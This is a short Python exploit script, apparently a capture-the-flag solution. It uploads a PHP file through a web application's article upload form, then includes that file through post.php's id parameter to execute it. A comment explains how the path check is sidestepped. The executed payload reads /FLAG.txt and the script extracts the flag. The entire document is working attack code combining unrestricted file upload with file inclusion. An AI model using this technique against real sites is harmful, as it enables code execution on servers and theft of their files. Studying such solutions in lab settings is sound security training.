import sys, re, uuid, urllib.request
base = sys.argv[1].rstrip('/')
name = 'a%s' % uuid.uuid4().hex[:8]
b = uuid.uuid4().hex
body = b''
for k, v in {'name': 'n', 'email': 'n@example.com'}.items():
    body += f'--{b}\r\nContent-Disposition: form-data; name="{k}"\r\n\r\n{v}\r\n'.encode()
body += (f'--{b}\r\nContent-Disposition: form-data; name="articleFile"; filename="{name}.php"\r\n'
         f'Content-Type: text/plain\r\n\r\n<?php echo file_get_contents("/FLAG.txt"); ?>\r\n--{b}--\r\n').encode()
urllib.request.urlopen(urllib.request.Request(base + '/posts/upload-article.php', body, {'Content-Type': 'multipart/form-data; boundary=' + b})).read()
# post.php appends .php and blocks "..", but uploads/ sits under posts/
out = urllib.request.urlopen(f'{base}/post.php?id=uploads/{name}').read().decode()
m = re.search(r'FLAG\{[^}]+\}', out)
print(m.group(0) if m else out[:500]); sys.exit(0 if m else 1)
